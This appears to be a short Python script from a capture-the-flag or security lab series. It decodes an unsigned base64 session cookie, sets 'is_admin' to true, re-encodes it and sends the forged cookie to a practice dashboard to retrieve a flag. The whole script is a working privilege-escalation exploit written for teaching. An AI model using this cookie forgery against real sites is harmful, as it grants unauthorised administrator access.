"""07 Cookie and session analysis: decode, modify, re-encode an unsigned cookie."""
import base64
import json
import requests
from common import BASE, step, show, find_flag, done

s = requests.Session()
s.get(f"{BASE}/cookie/login")
raw = s.cookies["session_data"]
show("cookie", raw)

step("Looks like base64 (A-Z a-z 0-9 + / =). Decode it")
data = json.loads(base64.b64decode(raw))
show("decoded", data)

step("No signature or MAC appended -> server cannot detect edits. Set is_admin=true")
data["is_admin"] = True
forged = base64.b64encode(json.dumps(data).encode()).decode()
show("forged", forged)

r = requests.get(f"{BASE}/cookie/dashboard", cookies={"session_data": forged})
show("response", r.text)
done(find_flag(r.text))
